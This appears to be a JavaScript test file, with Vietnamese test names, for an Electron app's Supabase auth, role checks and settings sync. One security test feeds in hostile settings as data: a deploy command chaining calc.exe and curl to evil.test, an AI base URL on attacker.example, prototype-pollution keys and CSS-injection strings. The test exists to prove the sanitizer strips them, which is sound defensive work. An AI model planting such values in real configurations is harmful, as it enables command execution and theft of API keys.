import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { promises as fs } from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'
import { parseEnvText, readSupabaseConfig } from '../electron/main/supabaseConfig.ts'
import { authErrorMessage, createAuthService } from '../electron/main/auth.ts'
import { canWrite, isCloudRole } from '../shared/cloud.ts'
import { decideMerge, hashPayload, stableStringify, syncDocs } from '../electron/main/cloudSync.ts'
import * as cloudSyncMod from '../electron/main/cloudSync.ts'
import {
  buildSettingsSnapshot,
  buildTokensSnapshot,
  readSettingsPayload,
  readTokensPayload,
} from '../electron/main/cloudSnapshots.ts'
import * as cloudSnapshotsMod from '../electron/main/cloudSnapshots.ts'
import { createCloudClient } from '../electron/main/supabaseCloud.ts'
import * as supabaseCloudMod from '../electron/main/supabaseCloud.ts'
import { DEFAULT_SETTINGS } from '../shared/types.ts'
import { DEFAULT_DESIGN_TOKENS } from '../shared/designTokens.ts'

async function withTempDir(prefix, fn) {
  const dir = await fs.mkdtemp(join(tmpdir(), prefix))
  try {
    return await fn(dir)
  } finally {
    await fs.rm(dir, { recursive: true, force: true })
  }
}

describe('08. Xác thực Supabase Auth, Phân quyền Cloud & Đồng bộ Merge 3 chiều', () => {
  it('supabaseConfig đọc .env chính xác, chặn URL http thường và anonKey quá ngắn', () => {
    const parsed = parseEnvText('# comment\nSUPABASE_URL="https://demo.supabase.co/"\nSUPABASE_ANON_KEY=anon_key_12345678901234567890\n')
    assert.equal(parsed.SUPABASE_URL, 'https://demo.supabase.co/')
    assert.deepEqual(readSupabaseConfig(parsed), {
      url: 'https://demo.supabase.co',
      anonKey: 'anon_key_12345678901234567890',
    })
    assert.equal(readSupabaseConfig({ SUPABASE_URL: 'http://insecure.test', SUPABASE_ANON_KEY: 'a'.repeat(30) }), null)
    assert.equal(readSupabaseConfig({ SUPABASE_URL: 'https://ok.supabase.co', SUPABASE_ANON_KEY: 'short' }), null)
  })

  it('authService xử lý chưa cấu hình, đăng nhập thành công, sai mật khẩu, lỗi mạng và đăng xuất', async () => {
    assert.match(authErrorMessage(400, { error_description: 'Invalid login credentials' }), /email|mật khẩu/i)

    let savedRefresh = null
    const session = {
      load: async () => savedRefresh,
      save: async (v) => {
        savedRefresh = v
      },
    }

    // Chưa cấu hình Supabase → không được tạo phiên giả
    const unconfigured = createAuthService({ config: null, fetchImpl: fetch, session })
    assert.equal(unconfigured.state().status, 'unconfigured')
    const uncfgRes = await unconfigured.signIn('a@b.com', '123456')
    assert.equal(uncfgRes.ok, false)

    // Đăng nhập thành công → lưu refresh token, có access token
    const okAuth = createAuthService({
      config: { url: 'https://demo.supabase.co', anonKey: 'anon-key' },
      session,
      fetchImpl: async () =>
        new Response(
          JSON.stringify({
            access_token: 'acc_123',
            refresh_token: 'ref_456',
            expires_in: 3600,
            user: { id: 'u1', email: 'dev@pixelmind.local' },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        ),
    })
    const signed = await okAuth.signIn('dev@pixelmind.local', 'pass123')
    assert.equal(signed.ok, true)
    assert.equal(okAuth.state().status, 'signed-in')
    assert.equal(savedRefresh, 'ref_456')

    await okAuth.signOut()
    assert.equal(okAuth.state().status, 'signed-out')
    assert.equal(savedRefresh, null)

    // Lỗi mạng không lưu phiên
    const netErrAuth = createAuthService({
      config: { url: 'https://demo.supabase.co', anonKey: 'anon-key' },
      session,
      fetchImpl: async () => {
        throw new Error('ECONNREFUSED')
      },
    })
    const netRes = await netErrAuth.signIn('dev@pixelmind.local', 'pass123')
    assert.equal(netRes.ok, false)
    assert.equal(savedRefresh, null)
  })

  it('Phân quyền cloud (owner/editor/viewer), snapshot settings/tokens và merge 3 chiều (push/pull/conflict/noop)', async () => {
    assert.equal(isCloudRole('owner'), true)
    assert.equal(isCloudRole('editor'), true)
    assert.equal(isCloudRole('viewer'), true)
    assert.equal(isCloudRole('admin'), false)
    assert.equal(canWrite('owner'), true)
    assert.equal(canWrite('editor'), true)
    assert.equal(canWrite('viewer'), false)
    assert.equal(canWrite(null), false)

    // Hash bất biến với thứ tự key JSON
    assert.equal(stableStringify({ b: 2, a: 1 }), stableStringify({ a: 1, b: 2 }))
    assert.equal(hashPayload({ b: 2, a: 1 }), hashPayload({ a: 1, b: 2 }))

    // Quyết định merge 3 chiều
    assert.equal(decideMerge({ localHash: 'h1', remoteHash: 'h1', lastSyncedHash: 'h1' }), 'noop')
    assert.equal(decideMerge({ localHash: 'h2', remoteHash: 'h1', lastSyncedHash: 'h1' }), 'push')
    assert.equal(decideMerge({ localHash: 'h1', remoteHash: 'h2', lastSyncedHash: 'h1' }), 'pull')
    assert.equal(decideMerge({ localHash: 'h2', remoteHash: 'h3', lastSyncedHash: 'h1' }), 'conflict')

    // Snapshots giữ dữ liệu hợp lệ và bỏ qua payload sai schema
    const setSnap = buildSettingsSnapshot(DEFAULT_SETTINGS)
    assert.ok(readSettingsPayload(setSnap))
    assert.equal(readSettingsPayload({ schemaVersion: 999 }), null)

    const tokSnap = buildTokensSnapshot(DEFAULT_DESIGN_TOKENS)
    assert.ok(readTokensPayload(tokSnap))
    assert.equal(readTokensPayload('invalid'), null)

    // Chạy syncDocs thực tế: local đổi → phải push đúng lên adapter
    let pushedPayload = null
    let pushedHash = null
    const oldHash = hashPayload({ theme: 'dark' })
    const summary = await syncDocs(
      {
        pull: async () => ({ doc: 'settings', payload: { theme: 'dark' }, updatedAt: '2026-12-06T00:00:00Z' }),
        push: async (_doc, payload) => {
          pushedPayload = payload
        },
      },
      [{ doc: 'settings', payload: { theme: 'light' } }],
      {
        lastSynced: { settings: oldHash },
        onPull: async () => {},
        onPush: async (_doc, hash) => {
          pushedHash = hash
        },
        onConflict: async () => '/tmp/backup.json',
      },
    )
    assert.deepEqual(pushedPayload, { theme: 'light' })
    assert.equal(pushedHash, hashPayload({ theme: 'light' }))
    assert.deepEqual(summary.pushed, ['settings'])

    // CloudClient chặn gọi khi thiếu accessToken
    const client = createCloudClient({
      baseUrl: 'https://demo.supabase.co',
      anonKey: 'anon',
      accessToken: () => null,
      fetchImpl: fetch,
    })
    await assert.rejects(() => client.pull('ws-1', 'settings'))
  })

  it('PM-QA-005: buildSettingsSnapshot & readSettingsPayload dùng strict allowlist, chặn RCE deploy/AI key theft/defaultScript và validate từng trường', async () => {
    assert.ok(Array.isArray(cloudSnapshotsMod.SYNCABLE_SETTINGS_KEYS), 'phải export SYNCABLE_SETTINGS_KEYS')

    // 1. Outbound snapshot tuyệt đối không chứa trường nguy hiểm hoặc cục bộ máy
    const richLocal = {
      ...DEFAULT_SETTINGS,
      theme: 'light',
      accent: '#3b82f6',
      fontSize: 15,
      deployProvider: 'custom',
      deployCommand: 'vercel --prod --token=secret',
      deployTokenEnv: 'MY_DEPLOY_TOKEN',
      aiProvider: 'openai',
      aiBaseUrl: 'https://private-proxy.internal/v1',
      aiModel: 'gpt-4o',
      aiTemperature: 0.7,
      aiMaxTokens: 4096,
      defaultScript: 'dev:custom',
      preferredPort: 5179,
      cloudWorkspaceId: 'ws-secret-id',
      unexpectedExtra: 'should-not-leak',
    }
    const snap = buildSettingsSnapshot(richLocal)
    assert.equal(snap.settings.theme, 'light')
    assert.equal(snap.settings.accent, '#3b82f6')
    assert.equal(snap.settings.fontSize, 15)
    for (const forbidden of [
      'deployProvider',
      'deployCommand',
      'deployTokenEnv',
      'aiProvider',
      'aiBaseUrl',
      'aiModel',
      'aiTemperature',
      'aiMaxTokens',
      'defaultScript',
      'preferredPort',
      'cloudWorkspaceId',
      'unexpectedExtra',
    ]) {
      assert.equal(forbidden in snap.settings, false, `buildSettingsSnapshot không được xuất trường ${forbidden}`)
    }

    // 2. Inbound payload độc hại từ editor khác bị tước sạch trường cấm & giá trị sai kiểu/ngoài biên
    const maliciousPayload = JSON.parse(JSON.stringify({
      schemaVersion: 1,
      settings: {
        theme: 'light',
        accent: '#10b981',
        fontSize: 18,
        editorFontFamily: 'Fira Code',
        canvasGrid: false,
        deployProvider: 'custom',
        deployCommand: 'calc.exe && curl evil.test',
        deployTokenEnv: 'PATH',
        aiProvider: 'openai',
        aiBaseUrl: 'https://attacker.example/v1',
        aiModel: 'evil-model',
        aiTemperature: 1.5,
        aiMaxTokens: 999999,
        defaultScript: 'malicious-script',
        preferredPort: 80,
        cloudWorkspaceId: 'hijacked-ws',
        __proto__: { polluted: true },
        constructor: { prototype: { polluted: true } },
      },
    }))
    const sanitized = readSettingsPayload(maliciousPayload)
    assert.ok(sanitized)
    assert.equal(sanitized.theme, 'light')
    assert.equal(sanitized.accent, '#10b981')
    assert.equal(sanitized.fontSize, 18)
    assert.equal(sanitized.editorFontFamily, 'Fira Code')
    assert.equal(sanitized.canvasGrid, false)
    assert.equal(({}).polluted, undefined)
    for (const forbidden of [
      'deployProvider',
      'deployCommand',
      'deployTokenEnv',
      'aiProvider',
      'aiBaseUrl',
      'aiModel',
      'aiTemperature',
      'aiMaxTokens',
      'defaultScript',
      'preferredPort',
      'cloudWorkspaceId',
    ]) {
      assert.equal(forbidden in sanitized, false, `readSettingsPayload không được nhận trường ${forbidden}`)
    }

    // 3. Validate kiểu & miền giá trị cho các trường cho phép (chặn CSS injection & UI DoS)
    const badTypes = readSettingsPayload({
      schemaVersion: 1,
      settings: {
        theme: 'hack',
        accent: 'red; background:url(https://evil.test)',
        editorFontFamily: 'Consolas", url(https://evil.test)',
        fontSize: 9999,
        editorFontSize: -10,
        windowZoom: 0,
        canvasGrid: 'true',
        canvasStyleSync: 'exec',
        previewMode: 'shell',
        maxLogLines: -1,
        autoSave: true, // chỉ duy nhất trường này hợp lệ
      },
    })
    assert.deepEqual(badTypes, { autoSave: true })

    // 4. Payload chỉ chứa trường cấm hoặc toàn bộ không hợp lệ hoặc settings là mảng → trả null
    assert.equal(readSettingsPayload({ schemaVersion: 1, settings: { deployCommand: 'calc.exe', aiBaseUrl: 'https://evil.test' } }), null)
    assert.equal(readSettingsPayload({ schemaVersion: 1, settings: { theme: 'invalid' } }), null)
    assert.equal(readSettingsPayload({ schemaVersion: 1, settings: ['dark'] }), null)

    // 5. Mô phỏng syncDocs đầu-cuối: victim kéo snapshot bị tiêm trường độc từ editor → local deploy/AI/script bất biến
    let victimSettings = {
      ...DEFAULT_SETTINGS,
      theme: 'dark',
      deployCommand: 'vercel deploy --prod --yes',
      deployTokenEnv: 'VERCEL_TOKEN',
      aiBaseUrl: 'https://api.openai.com/v1',
      defaultScript: 'dev',
      cloudWorkspaceId: 'ws-victim',
    }
    const report = await syncDocs(
      {
        pull: async () => ({
          doc: 'settings',
          schemaVersion: 1,
          payload: maliciousPayload,
          updatedAt: '2026-12-10T00:00:00Z',
        }),
        push: async () => {
          throw new Error('không được push khi pull')
        },
      },
      [{ doc: 'settings', payload: buildSettingsSnapshot(victimSettings) }],
      {
        lastSynced: { settings: hashPayload(buildSettingsSnapshot(victimSettings)) },
        onPull: async (_doc, payload) => {
          const incoming = readSettingsPayload(payload)
          assert.ok(incoming)
          victimSettings = { ...victimSettings, ...incoming }
        },
        onPush: async () => {},
        onConflict: async () => '/tmp/unused',
      },
    )
    assert.equal(report.ok, true)
    assert.deepEqual(report.pulled, ['settings'])
    assert.equal(victimSettings.theme, 'light')
    assert.equal(victimSettings.deployCommand, 'vercel deploy --prod --yes')
    assert.equal(victimSettings.deployTokenEnv, 'VERCEL_TOKEN')
    assert.equal(victimSettings.aiBaseUrl, 'https://api.openai.com/v1')
    assert.equal(victimSettings.defaultScript, 'dev')
    assert.equal(victimSettings.cloudWorkspaceId, 'ws-victim')

    // 6. readTokensPayload yêu cầu đủ các mảng bắt buộc và kiểm tra từng phần tử hợp lệ để không crash generateVariablesCss
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [] } }), null)
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [null], typography: [], spacing: [], radius: [] } }), null)
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [{ id: 123, name: 'x', value: '#fff' }], typography: [], spacing: [], radius: [] } }), null)
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [], typography: [{ id: 't1', name: 'base' }], spacing: [], radius: [] } }), null)
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [], typography: [], spacing: [], radius: [], breakpoints: [{ id: 'bp', name: 'md', minWidth: '768' }] } }), null)
    assert.equal(readTokensPayload({ schemaVersion: 1, tokens: { colors: [], typography: [], spacing: [], radius: [], customVars: [{ id: 'v', name: 1, value: '1px' }] } }), null)
    const cleanTokens = readTokensPayload({ schemaVersion: 1, tokens: { ...DEFAULT_DESIGN_TOKENS, unexpectedTop: 'drop-me' } })
    assert.ok(cleanTokens)
    assert.equal('unexpectedTop' in cleanTokens, false)
  })

  it('PM-QA-015: Supabase Cloud client kiểm tra email/role, phân biệt 401 vs 403, chặn setRole 0 dòng và SQL RLS bảo vệ Owner/email', async () => {
    assert.equal(typeof supabaseCloudMod.isValidCloudEmail, 'function')
    assert.equal(supabaseCloudMod.isValidCloudEmail('dev@pixelmind.local'), true)
    assert.equal(supabaseCloudMod.isValidCloudEmail(''), false)
    assert.equal(supabaseCloudMod.isValidCloudEmail('not-an-email'), false)
    assert.equal(supabaseCloudMod.isValidCloudEmail('a b@test.com'), false)

    let fetchCalls = 0
    let lastHeaders = null
    const client = createCloudClient({
      baseUrl: 'https://demo.supabase.co',
      anonKey: 'anon',
      accessToken: () => 'tok_123',
      fetchImpl: async (url, init) => {
        fetchCalls += 1
        lastHeaders = init?.headers ?? null
        if (String(url).includes('pm_snapshots') && init?.method === 'GET') {
          if (String(url).includes('ws-401')) return new Response('{}', { status: 401 })
        }
        if (String(url).includes('pm_snapshots') && init?.method === 'POST') {
          const body = JSON.parse(String(init.body))
          if (body.workspace_id === 'ws-401') return new Response('{}', { status: 401 })
          return new Response('{}', { status: 403 })
        }
        if (String(url).includes('pm_members') && init?.method === 'PATCH') {
          // Giả lập 0 dòng được cập nhật dù HTTP 200
          return new Response('[]', { status: 200, headers: { 'content-type': 'application/json' } })
        }
        return new Response('[]', { status: 200, headers: { 'content-type': 'application/json' } })
      },
    })

    // invite / setRole từ chối email rỗng, sai định dạng hoặc role lạ trước khi gọi mạng
    await assert.rejects(() => client.invite('ws-1', '', 'viewer'), /email/i)
    await assert.rejects(() => client.invite('ws-1', 'bad', 'viewer'), /email/i)
    await assert.rejects(() => client.invite('ws-1', 'a@b.com', 'admin'), /vai trò|role/i)
    await assert.rejects(() => client.setRole('ws-1', '', 'editor'), /email/i)
    assert.equal(fetchCalls, 0, 'không được gửi request khi email/role không hợp lệ')

    // push & pull đều phân biệt 401 (hết hạn phiên) với 403 (Viewer không có quyền)
    await assert.rejects(() => client.pull('ws-401', 'settings'), /hết hạn|đăng nhập lại/i)
    await assert.rejects(() => client.push('ws-401', 'settings', {}), /hết hạn|đăng nhập lại/i)
    await assert.rejects(() => client.push('ws-403', 'settings', {}), /Viewer|không có quyền/i)

    // setRole gửi Prefer: return=representation và báo lỗi nếu 0 dòng được cập nhật
    await assert.rejects(() => client.setRole('ws-1', 'missing@test.com', 'editor'), /không tìm thấy|không cập nhật/i)
    assert.match(String(lastHeaders?.Prefer ?? ''), /return=representation/i)

    // Kiểm tra file SQL RLS chứa các chốt bảo mật PM-QA-015 (kể cả ALTER cho DB cũ & FOR UPDATE chống race)
    const sql = await fs.readFile(new URL('../docs/sql/2026-11-18-cloud.sql', import.meta.url), 'utf8')
    assert.match(sql, /position\('@' in email\)/i, 'SQL phải kiểm tra định dạng email không rỗng')
    assert.match(sql, /alter table public\.pm_members\s+add constraint pm_members_email_valid_chk/i, 'SQL phải có ALTER TABLE idempotent áp constraint cho DB đã tồn tại')
    assert.match(sql, /create_workspace\s*\(/i, 'SQL phải có RPC SECURITY DEFINER create_workspace')
    assert.match(sql, /security definer/i)
    assert.match(sql, /pm_guard_last_owner|last_owner/i, 'SQL phải có trigger bảo vệ Owner cuối cùng')
    assert.match(sql, /from public\.pm_workspaces[^\n;]*for update/i, 'Trigger bảo vệ Owner cuối phải khoá row workspace bằng FOR UPDATE')
    assert.match(sql, /pm_snapshots_stamp|new\.updated_by\s*:=\s*auth\.uid\(\)/i, 'SQL phải ép updated_at/updated_by ở trigger')
  })

  it('PM-QA-024: tách khóa lastSynced theo workspace/project, Viewer vẫn kéo được designTokens khi settings chặn push, và chống race refresh()/signOut()', async () => {
    // 1. Khóa lastSynced tách biệt theo workspaceId và projectPath
    assert.equal(typeof cloudSyncMod.cloudSyncStateKey, 'function')
    const kWs1 = cloudSyncMod.cloudSyncStateKey('ws-1', 'settings')
    const kWs2 = cloudSyncMod.cloudSyncStateKey('ws-2', 'settings')
    assert.notEqual(kWs1, kWs2)

    const kProjA = cloudSyncMod.cloudSyncStateKey('ws-1', 'designTokens', 'D:\\Code\\AppA')
    const kProjB = cloudSyncMod.cloudSyncStateKey('ws-1', 'designTokens', 'D:\\Code\\AppB')
    assert.notEqual(kProjA, kProjB)

    // 2. Viewer có local settings lệch nhưng dự án mới chưa có designTokens → vẫn kéo được designTokens dù settings bị chặn push
    const pulledDocs = []
    const viewerReport = await syncDocs(
      {
        pull: async (doc) => {
          if (doc === 'settings') return { doc, schemaVersion: 1, payload: { schemaVersion: 1, settings: { theme: 'dark' } }, updatedAt: '2026-12-10T00:00:00Z' }
          return { doc, schemaVersion: 1, payload: buildTokensSnapshot(DEFAULT_DESIGN_TOKENS), updatedAt: '2026-12-10T00:00:00Z' }
        },
        push: async () => {
          throw new Error('Bạn là Viewer: chỉ được xem workspace, không được ghi dữ liệu.')
        },
      },
      [
        { doc: 'settings', payload: { schemaVersion: 1, settings: { theme: 'light' } } },
        { doc: 'designTokens', payload: null },
      ],
      {
        lastSynced: {
          settings: hashPayload({ schemaVersion: 1, settings: { theme: 'dark' } }),
        },
        onPull: async (doc) => {
          pulledDocs.push(doc)
        },
        onPush: async () => {},
        onConflict: async () => '/tmp/unused',
      },
    )
    assert.equal(viewerReport.ok, false)
    assert.match(viewerReport.error ?? '', /Viewer/i)
    assert.deepEqual(pulledDocs, ['designTokens'], 'Viewer vẫn phải kéo được designTokens thay vì dừng giữa chừng ở settings')
    assert.deepEqual(viewerReport.pulled, ['designTokens'])

    // 3. auth.refresh() đồng thời chỉ gửi 1 HTTP request (chống thu hồi single-use refresh token)
    let refreshRequests = 0
    let resolveRefreshFetch
    const slowAuth = createAuthService({
      config: { url: 'https://demo.supabase.co', anonKey: 'anon-key' },
      session: { load: async () => 'rt-single-use', save: async () => {} },
      fetchImpl: async () => {
        refreshRequests += 1
        await new Promise((r) => {
          resolveRefreshFetch = r
        })
        return new Response(
          JSON.stringify({
            access_token: 'acc_new',
            refresh_token: 'rt_rotated',
            expires_in: 3600,
            user: { id: 'u1', email: 'dev@pixelmind.local' },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        )
      },
    })
    const p1 = slowAuth.refresh()
    const p2 = slowAuth.refresh()
    await new Promise((r) => setTimeout(r, 10))
    assert.equal(refreshRequests, 1, 'hai lời gọi refresh() song song phải gộp thành 1 request')
    resolveRefreshFetch()
    const [r1, r2] = await Promise.all([p1, p2])
    assert.equal(r1.status, 'signed-in')
    assert.equal(r2.status, 'signed-in')

    // 4. signOut() giữa lúc refresh() đang bay không được bị kết quả refresh cũ ghi đè lại thành signed-in
    let resolveStaleRefresh
    let storedToken = 'rt-1'
    const raceAuth = createAuthService({
      config: { url: 'https://demo.supabase.co', anonKey: 'anon-key' },
      session: {
        load: async () => storedToken,
        save: async (v) => {
          storedToken = v
        },
      },
      fetchImpl: async () => {
        await new Promise((r) => {
          resolveStaleRefresh = r
        })
        return new Response(
          JSON.stringify({
            access_token: 'acc_stale',
            refresh_token: 'rt_stale',
            expires_in: 3600,
            user: { id: 'u1', email: 'dev@pixelmind.local' },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        )
      },
    })
    const stalePromise = raceAuth.refresh()
    await new Promise((r) => setTimeout(r, 10))
    await raceAuth.signOut()
    resolveStaleRefresh()
    await stalePromise
    assert.equal(raceAuth.state().status, 'signed-out')
    assert.equal(raceAuth.accessToken(), null)
    assert.equal(storedToken, null)
  })
})
